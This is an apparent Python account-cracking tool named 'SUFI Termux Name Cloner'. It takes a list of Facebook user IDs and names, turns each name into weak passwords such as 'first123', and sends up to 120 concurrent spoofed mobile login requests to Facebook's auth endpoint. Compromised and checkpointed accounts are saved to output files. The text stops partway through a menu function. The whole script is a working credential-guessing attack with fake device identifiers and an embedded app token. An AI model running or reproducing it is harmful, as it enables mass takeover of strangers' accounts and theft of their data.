#!/usr/bin/env python3
"""
SUFI Termux Name Cloner - single-session, async fast mode (same raw
HTTP/1.1 keep-alive engine style as ROOH Lite engine, method A).

- Streams the FULL names list from the top (no 50k cap).
- Same name-based password templates and b-graph /auth/login request as ROOH.
- Single fixed HUD line: Checked / Speed / OK / CP / Blk.
- Hits go to simpleok.txt / simplecp.txt.
- On Ctrl+C / end: used names move to used_names.txt and are removed from
  names_full.txt.gz.

Termux install:
  pkg install -y python git
Run:
  python sufi_runner.py
"""

import asyncio
import gzip
import json
import os
import random
import re
import shutil
import signal
import sys
import time
import urllib.parse
import uuid
from pathlib import Path

BASE_DIR = Path(__file__).resolve().parent
FULL_FILE = BASE_DIR / "names_full.txt.gz"
USED_FILE = BASE_DIR / "used_names.txt"
PENDING_FILE = BASE_DIR / "pending_remove.txt"
STATE_FILE = BASE_DIR / "state.json"
OK_FILE = BASE_DIR / "simpleok.txt"
CP_FILE = BASE_DIR / "simplecp.txt"
USED_HEADER = "# Used names - appended by sufi_runner.py\n"

ENDPOINT = os.environ.get("SUFI_ENDPOINT", "https://b-graph.facebook.com/auth/login")
try:
    WORKERS = max(1, min(120, int(os.environ.get("SUFI_WORKERS", "50"))))
except Exception:
    WORKERS = 50
REQUEST_TIMEOUT = 8.0

# Exact ROOH Option 15 / random-UA list (30 iPhone UAs, picked per request)
RANDOM_IPHONE_UAS = [
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.3 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_0 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.0 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.7.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.7 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_4 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_11 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7.11 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7_10 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7.10 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.7 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6.1 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_3 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/132.0.6834.122 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/131.0.6778.154 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/130.0.6723.107 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/129.0.6668.69 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) CriOS/127.0.6533.107 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/132.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/131.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_7 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) FxiOS/131.0 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) EdgiOS/127.0.2651.109 Mobile/15E148 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) EdgiOS/130.0.2849.80 Mobile/15E148 Safari/605.1.15",
]

BGRAPH_HEADERS = {
    "Host": "graph.facebook.com",
    "User-Agent": RANDOM_IPHONE_UAS[0],
    "Content-Type": "application/x-www-form-urlencoded",
    "X-FB-Net-HNI": "25227",
    "X-FB-SIM-HNI": "29752",
    "X-FB-Connection-Type": "MOBILE.LTE",
    "X-Tigon-Is-Retry": "False",
    "x-fb-session-id": "nid=jiZ+yNNBgbwC;pid=Main;tid=132;",
    "x-fb-device-group": "5120",
    "X-FB-Friendly-Name": "ViewerReactionsMutation",
    "X-FB-Request-Analytics-Tags": "graphservice",
    "X-FB-HTTP-Engine": "Liger",
    "X-FB-Client-IP": "True",
    "X-FB-Server-Cluster": "True",
    "x-fb-connection-token": "d29d67d37eca387482a8a5b740f84f62",
    "Accept-Encoding": "identity",
    "Connection": "keep-alive",
}

# Run state (single event loop, no threads/locks needed)
STOP = False
PRODUCER_DONE = False
USED_ROWS = []
USED_UIDS = set()
STATS = {
    "checked": 0, "ok": 0, "cp": 0, "err": 0, "blk": 0,
    "speed": 0.0, "peak": 0.0, "t0": 0.0, "last_t": 0.0, "last_checked": 0,
}
SSL_CTX = None
EP_HOST = ""
EP_PORT = 443
EP_PATH = "/auth/login"
EP_SSL = True


# ---------------------------------------------------------------------------
# Name list / state helpers
# ---------------------------------------------------------------------------
def parse_row(line):
    s = line.strip().lstrip("\ufeff")
    if not s or s.startswith("#") or "|" not in s:
        return None
    parts = [p.strip() for p in s.split("|")]
    uid = parts[0] if parts else ""
    if not uid.isdigit():
        return None
    first = parts[1] if len(parts) >= 2 else ""
    last = parts[2] if len(parts) >= 3 else ""
    if first and not last and " " in first:
        sp = first.split()
        first, last = sp[0], sp[-1]
    if not first and last:
        first, last = last, ""
    if not first:
        return None
    return (uid, first, last)


def row_line(row):
    return f"{row[0]}|{row[1]}|{row[2]}\n"


def read_rows(path):
    rows = []
    seen = set()
    if not path.exists():
        return rows
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            row = parse_row(raw)
            if not row or row[0] in seen:
                continue
            seen.add(row[0])
            rows.append(row)
    return rows


def count_rows(path):
    if not path.exists():
        return 0
    n = 0
    with open(path, "r", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            s = raw.strip().lstrip("\ufeff")
            if s and not s.startswith("#"):
                n += 1
    return n


def ensure_used_file():
    if not USED_FILE.exists() or USED_FILE.stat().st_size == 0:
        with open(USED_FILE, "w", encoding="utf-8", newline="\n") as f:
            f.write(USED_HEADER)


def clear_pending():
    with open(PENDING_FILE, "w", encoding="utf-8", newline="\n") as f:
        pass


def ensure_files():
    ensure_used_file()
    if not PENDING_FILE.exists():
        clear_pending()
    for p in (OK_FILE, CP_FILE):
        if not p.exists():
            p.touch()


def save_state(remaining, used):
    tmp = STATE_FILE.with_name(STATE_FILE.name + ".tmp")
    with open(tmp, "w", encoding="utf-8", newline="\n") as f:
        json.dump({"remaining": int(remaining), "used": int(used)}, f)
    os.replace(tmp, STATE_FILE)


def count_full():
    n = 0
    with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            if raw.strip():
                n += 1
    return n


def rewrite_full_excluding(exclude_uids):
    tmp = FULL_FILE.with_name(FULL_FILE.name + ".tmp")
    kept = 0
    with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as fi, \
            gzip.open(tmp, "wt", encoding="utf-8", errors="ignore", newline="\n", compresslevel=6) as fo:
        for raw in fi:
            s = raw.strip()
            if not s or s.startswith("#"):
                continue
            uid = s.split("|", 1)[0].strip()
            if uid in exclude_uids:
                continue
            fo.write(s + "\n")
            kept += 1
    os.replace(tmp, FULL_FILE)
    return kept


def rewrite_full_with_restore(used_rows):
    tmp = FULL_FILE.with_name(FULL_FILE.name + ".tmp")
    seen = set()
    total = 0
    with gzip.open(tmp, "wt", encoding="utf-8", errors="ignore", newline="\n", compresslevel=6) as fo:
        for row in used_rows:
            uid = row[0]
            if uid in seen:
                continue
            seen.add(uid)
            fo.write(row_line(row))
            total += 1
        with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as fi:
            for raw in fi:
                s = raw.strip()
                if not s or s.startswith("#"):
                    continue
                uid = s.split("|", 1)[0].strip()
                if uid in seen:
                    continue
                seen.add(uid)
                fo.write(s + "\n")
                total += 1
    os.replace(tmp, FULL_FILE)
    return total


def load_state():
    ensure_files()
    pending = read_rows(PENDING_FILE)
    if pending:
        print("[i] Recovering last run's pending removals...", flush=True)
        pending_uids = {r[0] for r in pending}
        used_rows = read_rows(USED_FILE)
        have = {r[0] for r in used_rows}
        missing = [r for r in pending if r[0] not in have]
        if missing:
            with open(USED_FILE, "a", encoding="utf-8", newline="\n") as f:
                for r in missing:
                    f.write(row_line(r))
        remaining = rewrite_full_excluding(pending_uids)
        clear_pending()
        used_count = len(have) + len(missing)
        save_state(remaining, used_count)
        return remaining, used_count

    if STATE_FILE.exists():
        try:
            with open(STATE_FILE, "r", encoding="utf-8") as f:
                st = json.load(f)
            rem = int(st["remaining"])
            used = int(st["used"])
            if rem >= 0 and used >= 0:
                actual_used = count_rows(USED_FILE)
                if actual_used != used:
                    save_state(rem, actual_used)
                return rem, actual_used
        except Exception:
            pass

    remaining = count_full()
    used_count = count_rows(USED_FILE)
    save_state(remaining, used_count)
    return remaining, used_count


# ---------------------------------------------------------------------------
# Password templates (same as ROOH Option 2)
# ---------------------------------------------------------------------------
def _apply_name_case(raw_name, mode_token):
    if not raw_name:
        return ""
    if mode_token.isupper():
        return raw_name.upper()
    if mode_token[0].isupper():
        return raw_name[:1].upper() + raw_name[1:].lower()
    return raw_name.lower()


def build_passwords_from_templates(first_name, last_name, templates):
    fn = str(first_name or "").strip()
    ln = str(last_name or "").strip()
    out = []
    seen = set()
    for tpl in templates:
        t = str(tpl or "").strip()
        if not t:
            continue
        has_first = bool(re.search(r"first", t, re.I))
        has_last = bool(re.search(r"last", t, re.I))
        if has_first and not fn:
            continue
        if has_last and not ln:
            continue
        pw = re.sub(
            r"(?i)(first|last)",
            lambda m: _apply_name_case(fn if m.group(1).lower() == "first" else ln, m.group(1)),
            t,
        )
        if pw and pw not in seen:
            seen.add(pw)
            out.append(pw)
    return tuple(out)


def prompt_name_password_templates():
    print("\n=== SELECT NAME-BASED PASSWORD TEMPLATE (CASE-SENSITIVE) ===")
    print("  [1 / A] Lowercase Default : first123, last123, first12345, last12345")
    print("  [2 / B] Capitalized Mode  : First123, Last123, First12345, Last12345")
    print("  [3 / C] Manual Custom     : Enter your own patterns (e.g. first786 First321 last1122)")
    ch = input("SELECT OPTION (1/2/3 or A/B/C) [Default: 1]: ").strip().upper()
    if ch in ("2", "B"):
        return "B", ("First123", "Last123", "First12345", "Last12345")
    if ch in ("3", "C"):
        print("\n=== MANUAL CASE-SENSITIVE TEMPLATE MODE ===")
        print("Rules: 'first' = lowercase | 'First' = Capitalized | 'FIRST' = ALL CAPS")
        print("Examples: first786 first321 Last123  (separate with spaces or commas)")
        while True:
            raw = input("Enter templates: ").strip()
            parts = [p.strip() for p in re.split(r"[, \t]+", raw) if p.strip()]
            if parts:
                return "C", tuple(parts)
            print("[!] Please enter at least 1 password pattern.")
    return "A", ("first123", "last123", "first12345", "last12345")


def first_list_row():
    with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            row = parse_row(raw)
            if row:
                return row
    return None


def creationyear(uid):
    if len(uid) == 15:
        if uid.startswith(("1000000000", "100000000", "10000000", "1000000",
                           "1000001", "1000002", "1000003", "1000004", "1000005")):
            return "2009"
        if uid.startswith(("1000006", "1000007", "1000008", "1000009", "100001")):
            return "2010"
        if uid.startswith(("100002", "100003")):
            return "2011"
        if uid.startswith("100004"):
            return "2012"
        if uid.startswith(("100005", "100006")):
            return "2013"
        if uid.startswith(("100007", "100008")):
            return "2014"
        if uid.startswith("100009"):
            return "2015"
        if uid.startswith("10001"):
            return "2016"
        if uid.startswith("10002"):
            return "2017"
        if uid.startswith("10003"):
            return "2018"
        if uid.startswith("10004"):
            return "2019"
        if uid.startswith("10005"):
            return "2020"
        if uid.startswith("10006"):
            return "2021"
        if uid.startswith(("10007", "10008")):
            return "2022"
        if uid.startswith("10009"):
            return "2023"
        return "2024+"
    if len(uid) in (9, 10):
        return "2008"
    if len(uid) == 8:
        return "2007"
    if len(uid) == 7:
        return "2006"
    if len(uid) == 14 and uid.startswith("61"):
        return "2024"
    return "Unknown"


# ---------------------------------------------------------------------------
# Raw async HTTP/1.1 keep-alive client (same style as ROOH Lite engine)
# ---------------------------------------------------------------------------
async def _http1_exchange(reader, writer, method, path, body=b"", headers=None, timeout=9.0):
    hdrs = dict(headers or {})
    hdr_lines = [f"{method} {path} HTTP/1.1"]
    for k, v in hdrs.items():
        hdr_lines.append(f"{k}: {v}")
    low_keys = {k.lower() for k in hdrs}
    if "accept-encoding" not in low_keys:
        hdr_lines.append("Accept-Encoding: identity")
    if "connection" not in low_keys:
        hdr_lines.append("Connection: keep-alive")
    if body:
        hdr_lines.append(f"Content-Length: {len(body)}")
    raw_req = ("\r\n".join(hdr_lines) + "\r\n\r\n").encode("ascii") + body

    writer.write(raw_req)
    await asyncio.wait_for(writer.drain(), timeout=timeout)
    raw_hdr = await asyncio.wait_for(reader.readuntil(b"\r\n\r\n"), timeout=timeout)

    lines = raw_hdr.decode("latin-1", errors="replace").split("\r\n")
    parts = lines[0].split(" ", 2)
    status = int(parts[1]) if len(parts) > 1 and parts[1].isdigit() else 0
    resp_hdrs = {}
    for ln in lines[1:]:
        if ":" in ln:
            k, v = ln.split(":", 1)
            resp_hdrs[k.strip().lower()] = v.strip()

    should_close = resp_hdrs.get("connection", "").lower() == "close"
    if "chunked" in resp_hdrs.get("transfer-encoding", "").lower():
        chunks = []
        while True:
            sz_raw = await asyncio.wait_for(reader.readline(), timeout=timeout)
            sz_tok = sz_raw.split(b";", 1)[0].strip()
            sz = int(sz_tok, 16)
            if sz == 0:
                while await asyncio.wait_for(reader.readline(), timeout=timeout) != b"\r\n":
                    pass
                break
            chunks.append(await asyncio.wait_for(reader.readexactly(sz), timeout=timeout))
            await asyncio.wait_for(reader.readexactly(2), timeout=timeout)
        resp_bytes = b"".join(chunks)
    elif "content-length" in resp_hdrs:
        clen = int(resp_hdrs["content-length"] or "0")
        resp_bytes = await asyncio.wait_for(reader.readexactly(clen), timeout=timeout) if clen > 0 else b""
    else:
        resp_bytes = await asyncio.wait_for(reader.read(65536), timeout=timeout)
        should_close = True

    if "gzip" in resp_hdrs.get("content-encoding", "").lower() and resp_bytes:
        try:
            resp_bytes = gzip.decompress(resp_bytes)
        except Exception:
            pass

    return status, resp_hdrs, resp_bytes.decode("utf-8", errors="replace"), should_close


class BGraphClient:
    def __init__(self):
        self.reader = None
        self.writer = None

    def close(self):
        w = self.writer
        self.reader = None
        self.writer = None
        if w is not None:
            try:
                w.close()
            except Exception:
                pass

    def _alive(self):
        w = self.writer
        if self.reader is None or w is None or w.is_closing():
            return False
        try:
            if w.transport is not None and w.transport.is_closing():
                return False
        except Exception:
            pass
        return True

    async def _ensure(self, timeout=8.0):
        if self._alive():
            return
        self.close()
        if EP_SSL:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(EP_HOST, EP_PORT, ssl=SSL_CTX, server_hostname=EP_HOST),
                timeout=timeout,
            )
        else:
            reader, writer = await asyncio.wait_for(
                asyncio.open_connection(EP_HOST, EP_PORT),
                timeout=timeout,
            )
        self.reader = reader
        self.writer = writer

    async def request(self, path, body, headers, timeout=REQUEST_TIMEOUT):
        await self._ensure(timeout=min(8.0, timeout))
        try:
            _, _, txt, should_close = await _http1_exchange(
                self.reader, self.writer, "POST", path,
                body=body, headers=headers, timeout=timeout
            )
        except Exception:
            self.close()
            raise
        if should_close:
            self.close()
        return txt


# ---------------------------------------------------------------------------
# HUD (single fixed line, no scrolling)
# ---------------------------------------------------------------------------
HUD_LAST_LEN = 0


def _hud_line_text():
    now = time.time()
    dt = now - STATS["last_t"]
    if dt >= 0.2:
        inst = (STATS["checked"] - STATS["last_checked"]) / dt
        STATS["speed"] = inst
        STATS["last_checked"] = STATS["checked"]
        STATS["last_t"] = now
        if inst > STATS["peak"]:
            STATS["peak"] = inst

    checked = STATS["checked"]
    ok, cp, blk = STATS["ok"], STATS["cp"], STATS["blk"]
    speed = STATS["speed"]
    cols = shutil.get_terminal_size((60, 20)).columns

    candidates = [
        f"Checked:{checked:,} | {speed:.1f}/s | OK:{ok:,} | CP:{cp:,} | Blk:{blk:,}",
        f"Checked:{checked:,} {speed:.1f}/s OK:{ok:,} CP:{cp:,} Blk:{blk:,}",
        f"Checked:{checked:,} {speed:.0f}/s OK:{ok:,} CP:{cp:,} Blk:{blk:,}",
        f"Chk:{checked:,} {speed:.0f}/s O:{ok:,} P:{cp:,} B:{blk:,}",
    ]
    for c in candidates:
        if len(c) <= cols - 1:
            return c
    return candidates[-1]


def render_hud(state_remaining=None):
    global HUD_LAST_LEN
    msg = _hud_line_text()
    pad = max(0, HUD_LAST_LEN - len(msg))
    sys.stdout.write("\r" + msg + (" " * pad))
    sys.stdout.flush()
    HUD_LAST_LEN = len(msg)


def hud_line(text):
    global HUD_LAST_LEN
    visible = len(re.sub(r"\x1b\[[0-9;]*m", "", text))
    pad = max(0, HUD_LAST_LEN - visible)
    sys.stdout.write("\r" + text + (" " * pad) + "\n")
    sys.stdout.flush()
    HUD_LAST_LEN = 0


async def hud_loop(state, done_event):
    while not done_event.is_set():
        render_hud(state["remaining"])
        try:
            await asyncio.wait_for(done_event.wait(), timeout=0.25)
        except asyncio.TimeoutError:
            pass


# ---------------------------------------------------------------------------
# Request classification
# ---------------------------------------------------------------------------
def _is_email_confirm_error(err_obj):
    try:
        if not isinstance(err_obj, dict):
            return False
        msg = str(err_obj.get("message", "") or "").lower()
        sub = err_obj.get("error_subcode")
        if str(sub) == "1348058":
            return True
        if "confirm" in msg and ("e-mail" in msg or "email" in msg):
            return True
    except Exception:
        pass
    return False


def _is_cp_error(err_obj):
    try:
        if not isinstance(err_obj, dict):
            return False
        msg = str(err_obj.get("message", "") or "").lower()
        if "www.facebook.com" not in msg:
            return False
        if _is_email_confirm_error(err_obj):
            return False
        return True
    except Exception:
        return False


def save_simple(path, uid, pw):
    with open(path, "a", encoding="utf-8", newline="\n") as f:
        f.write(f"{uid}|{pw}\n")
        f.flush()


def make_body(uid, pw):
    return urllib.parse.urlencode({
        "adid": str(uuid.uuid4()), "format": "json",
        "device_id": str(uuid.uuid4()), "cpl": "true",
        "family_device_id": str(uuid.uuid4()),
        "credentials_type": "device_based_login_password",
        "error_detail_type": "button_with_disabled",
        "source": "device_based_login", "email": str(uid),
        "password": str(pw),
        "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
        "generate_session_cookies": "1", "meta_inf_fbmeta": "",
        "advertiser_id": str(uuid.uuid4()),
        "currently_logged_in_userid": "0", "locale": "en_US",
        "client_country_code": "US", "method": "auth.login",
        "fb_api_req_friendly_name": "authenticate",
        "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
        "api_key": "882a8490361da98702bf97a021ddc14d",
    }).encode("utf-8")


async def process_uid_async(row, templates, cli):
    """Returns (completed, counted_as_checked)."""
    uid, first, last = row
    passwords = build_passwords_from_templates(first, last, templates)
    if not passwords:
        return True, False

    real_reply = False
    for pw in passwords:
        if STOP:
            return False, real_reply

        res = None
        net_counted = False
        while not STOP:
            try:
                body = make_body(uid, pw)
                headers = dict(BGRAPH_HEADERS)
                headers["User-Agent"] = random.choice(RANDOM_IPHONE_UAS)
                txt = await cli.request(EP_PATH, body, headers, timeout=REQUEST_TIMEOUT)
                try:
                    res = json.loads(txt)
                except Exception:
                    STATS["err"] += 1
                    res = None
                break
            except asyncio.CancelledError:
                raise
            except Exception:
                cli.close()
                if not net_counted:
                    STATS["err"] += 1
                    net_counted = True
                if STOP:
                    return False, real_reply
                await asyncio.sleep(0.4)

        if STOP:
            return False, real_reply
        if res is None:
            return True, real_reply

        real_reply = True
        if isinstance(res, dict) and "session_key" in res:
            save_simple(OK_FILE, uid, pw)
            STATS["ok"] += 1
            hud_line(f"\033[1;32m[OK]\033[0m (SUFI-NAME) = {uid} = {pw} = {creationyear(uid)}")
            return True, True

        err_obj = res.get("error", {}) if isinstance(res, dict) else {}
        if _is_email_confirm_error(err_obj):
            save_simple(OK_FILE, uid, pw)
            STATS["ok"] += 1
            hud_line(f"\033[1;32m[OK]\033[0m (SUFI-NAME) = {uid} = {pw} = {creationyear(uid)}")
            return True, True
        if _is_cp_error(err_obj):
            save_simple(CP_FILE, uid, pw)
            STATS["cp"] += 1
            hud_line(f"\033[1;31m[CP]\033[0m (SUFI-NAME CP) = {uid} = {pw} = {creationyear(uid)}")
            return True, True

        err_msg = str(err_obj.get("message", "") or "")
        err_low = err_msg.lower()
        err_code = err_obj.get("code")

        if err_code in (368, 613) or any(
            tok in err_low for tok in
            ("temporarily blocked", "too many", "calls to this api", "please try again later")
        ):
            STATS["blk"] += 1
            return True, False

        # 405 / abusive / disallowed / 401 / wrong password:
        # same as ROOH name mode -> real reply, try the next password template.
        if err_code == 400 or "invalid username or email" in err_low \
                or "doesn't appear to belong" in err_low \
                or "does not appear to belong" in err_low:
            return True, True  # UID invalid -> stop passwords for this name

        # 401 / wrong password / other -> next password template
    return True, real_reply


# ---------------------------------------------------------------------------
# Async session
# ---------------------------------------------------------------------------
async def producer_async(q):
    global PRODUCER_DONE
    i = 0
    with gzip.open(FULL_FILE, "rt", encoding="utf-8", errors="ignore") as f:
        for raw in f:
            if STOP:
                break
            row = parse_row(raw)
            if not row:
                continue
            while not STOP:
                try:
                    q.put_nowait(row)
                    break
                except asyncio.QueueFull:
                    await asyncio.sleep(0.02)
            i += 1
            if (i & 127) == 0:
                await asyncio.sleep(0)
    PRODUCER_DONE = True


async def worker_async(q, templates, cli):
    try:
        while not STOP:
            try:
                row = await asyncio.wait_for(q.get(), timeout=0.25)
            except asyncio.TimeoutError:
                if PRODUCER_DONE and q.empty():
                    break
                continue
            if row is None:
                break
            if STOP:
                break
            if row[0] in USED_UIDS:
                continue
            completed, counted = await process_uid_async(row, templates, cli)
            if completed:
                USED_UIDS.add(row[0])
                USED_ROWS.append(row)
                if counted:
                    STATS["checked"] += 1
    except asyncio.CancelledError:
        pass
    finally:
        cli.close()


async def stop_canceller(workers):
    while not STOP:
        await asyncio.sleep(0.05)
    await asyncio.sleep(0.8)
    for w in workers:
        if not w.done():
            w.cancel()


async def run_session_async(state, templates):
    global STOP, PRODUCER_DONE, USED_ROWS, USED_UIDS, STATS, HUD_LAST_LEN
    STOP = False
    PRODUCER_DONE = False
    HUD_LAST_LEN = 0
    USED_ROWS = []
    USED_UIDS = set()
    t0 = time.time()
    STATS = {
        "checked": 0, "ok": 0, "cp": 0, "err": 0, "blk": 0,
        "speed": 0.0, "peak": 0.0, "t0": t0, "last_t": t0, "last_checked": 0,
    }

    done_event = asyncio.Event()
    q = asyncio.Queue(maxsize=max(4, WORKERS * 2))
    workers = [asyncio.create_task(worker_async(q, templates, BGraphClient()))
               for _ in range(WORKERS)]
    producer_task = asyncio.create_task(producer_async(q))
    hud_task = asyncio.create_task(hud_loop(state, done_event))
    stopper_task = asyncio.create_task(stop_canceller(workers))

    try:
        await asyncio.gather(producer_task, *workers, return_exceptions=True)
    finally:
        done_event.set()
        stopper_task.cancel()
        hud_task.cancel()
        try:
            await asyncio.gather(stopper_task, hud_task, return_exceptions=True)
        except Exception:
            pass


def finalize_session(state):
    rows = list(USED_ROWS)
    if not rows:
        return
    uids = {r[0] for r in rows}
    ensure_used_file()
    with open(PENDING_FILE, "a", encoding="utf-8", newline="\n") as pf, \
            open(USED_FILE, "a", encoding="utf-8", newline="\n") as uf:
        for r in rows:
            line = row_line(r)
            pf.write(line)
            uf.write(line)
        pf.flush()
        uf.flush()
    remaining = rewrite_full_excluding(uids)
    clear_pending()
    state["remaining"] = remaining
    state["used"] = state["used"] + len(rows)
    save_state(remaining, state["used"])


def _on_sigint(signum, frame):
    global STOP
    STOP = True


def run_tool(state):
    global ENDPOINT, EP_HOST, EP_PORT, EP_PATH, EP_SSL, SSL_CTX
    mode_code, templates = prompt_name_password_templates()

    sample = first_list_row()
    if sample:
        sample_pws = build_passwords_from_templates(sample[1], sample[2], templates)
        print(f"\n[+] Templates ({mode_code}) : {list(templates)}")
        print(f"[+] Sample {sample[0]} ({sample[1]} {sample[2]}) -> Passwords: {list(sample_pws)}")

    parsed = urllib.parse.urlsplit(ENDPOINT)
    EP_SSL = (parsed.scheme or "https").lower() == "https"
    EP_HOST = parsed.hostname or "b-graph.facebook.com"
    EP_PORT = int(parsed.port or (443 if EP_SSL else 80))
    EP_PATH = parsed.path or "/auth/login"
    if parsed.query:
        EP_PATH += "?" + parsed.query
    SSL_CTX = __import__("ssl").create_default_context()

    print(f"[+] Names left: {state['remaining']:,} | Workers: {WORKERS} (async fast mode)")
    print(f"[+] OK -> {OK_FILE.name} | CP -> {CP_FILE.name}")
    print("[+] Auto-starting... Ctrl+C stops & saves the session.\n")

    ensure_files()
    for p in (OK_FILE, CP_FILE):
        try:
            p.touch(exist_ok=True)
        except Exception:
            pass

    old_sigint = signal.getsignal(signal.SIGINT)

    async def _amain():
        loop = asyncio.get_running_loop()
        try:
            loop.add_signal_handler(signal.SIGINT, _on_sigint)
        except (NotImplementedError, RuntimeError):
            signal.signal(signal.SIGINT, _on_sigint)
        sys.stdout.write("\033[?25l")  # hide cursor
        sys.stdout.flush()
        try:
            await run_session_async(state, templates)
        finally:
            sys.stdout.write("\033[?25h")
            sys.stdout.flush()

    try:
        asyncio.run(_amain())
    except KeyboardInterrupt:
        STOP = True
    finally:
        try:
            signal.signal(signal.SIGINT, old_sigint)
        except Exception:
            pass

    elapsed = max(0.001, time.time() - STATS["t0"])
    avg_speed = STATS["checked"] / elapsed
    peak_speed = max(STATS["peak"], avg_speed)
    used_now = len(USED_ROWS)

    print()
    if used_now:
        finalize_session(state)

    print(f"\n[?] NAME-LIST Stopped | Checked: {STATS['checked']:,} | OK: {STATS['ok']} "
          f"| CP: {STATS['cp']} | Err:{STATS['err']:,} Blk:{STATS['blk']:,} "
          f"| Avg: {avg_speed:.1f}/s | Peak: {peak_speed:.1f}/s")
    print(f"    OK saved -> {OK_FILE.name} | CP saved -> {CP_FILE.name}")
    print(f"    Session used -> {USED_FILE.name}: {used_now:,} | Names left: {state['remaining']:,}")
    input("\nPress Enter to return to menu...")


# ---------------------------------------------------------------------------
# Menu
# ---------------------------------------------------------------------------
def reset_all(state):
    if state["used"] <= 0 and not read_rows(USED_FILE):
        print("\n[!] used_names.txt is already empty.")
        input("Press Enter...")
